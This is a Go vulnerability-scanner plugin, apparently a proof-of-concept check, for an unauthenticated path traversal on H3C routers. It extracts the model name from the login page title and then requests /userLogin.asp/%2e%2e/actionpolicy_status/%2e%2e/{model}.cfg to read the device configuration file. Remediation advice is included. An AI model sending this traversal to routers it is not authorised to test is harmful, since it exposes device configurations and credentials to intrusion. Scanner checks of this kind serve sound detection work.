//go:build ignore

// @meta:Name=华三路由器 userLogin.asp 信息泄露（配置文件读取）
// @meta:Level=high
// @meta:Description=华三路由器 /userLogin.asp 页面标题中包含设备型号（model），且该路径存在目录遍历缺陷：/userLogin.asp/../actionpolicy_status/../{model}.cfg 可绕过鉴权读取设备配置文件。
// @meta:Description+=本 POC 先从登录页标题提取型号名，再利用该型号名拼接待读取的配置文件路径；判定依据为第二次请求返回 200 且响应体中出现提取到的型号名（配置文件内含型号字符串）。
// @meta:Solution=升级设备固件到官方修复版本；对用户态可访问的静态资源路径做规范化校验，禁止 URL 中的目录遍历序列绕过鉴权。
// @meta:Lang=hardware
// @meta:Tags=info-leak,file-read
// @meta:Confidence=80
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=H3C Router userLogin.asp Config File Read via Path Traversal
// @meta:Description.en=The H3C router login page /userLogin.asp leaks the device model in its title, and the path allows directory traversal to read {model}.cfg without authentication. Detection: second request returns 200 with the extracted model name in the body.
// @meta:Solution.en=Upgrade the firmware; normalize and validate static resource paths to block directory traversal used to bypass authentication.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：访问登录页，提取页面标题中的设备型号
	resp := scan.HTTP("GET", base+"/userLogin.asp", nil, "")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}
	model := scan.RegexExtract(resp.Body, `<title>(.*?)系统管理</title>`)
	if model == "" {
		return
	}

	// 步骤2：利用目录遍历读取型号对应的配置文件
	// 遍历序列使用 URL 编码的 %2e%2e，避免客户端路径规范化破坏原始路径形态
	url2 := base + "/userLogin.asp/%2e%2e/actionpolicy_status/%2e%2e/" + model + ".cfg"
	resp2 := scan.HTTP("GET", url2, nil, "")
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}

	if resp2.StatusCode == 200 && scan.Contains(resp2.Body, model) {
		scan.Report(scan.VulnFinding{
			Name:     "华三路由器 userLogin.asp 配置文件读取",
			Detail:   "未认证情况下利用 /userLogin.asp 路径遍历读取设备型号配置文件 " + model + ".cfg，泄露设备配置信息",
			Evidence: "GET /userLogin.asp/%2e%2e/actionpolicy_status/%2e%2e/" + model + ".cfg 返回 200，响应体包含型号名 " + model,
			Level:    "high",
			URL:      url2,
		})
	}
}
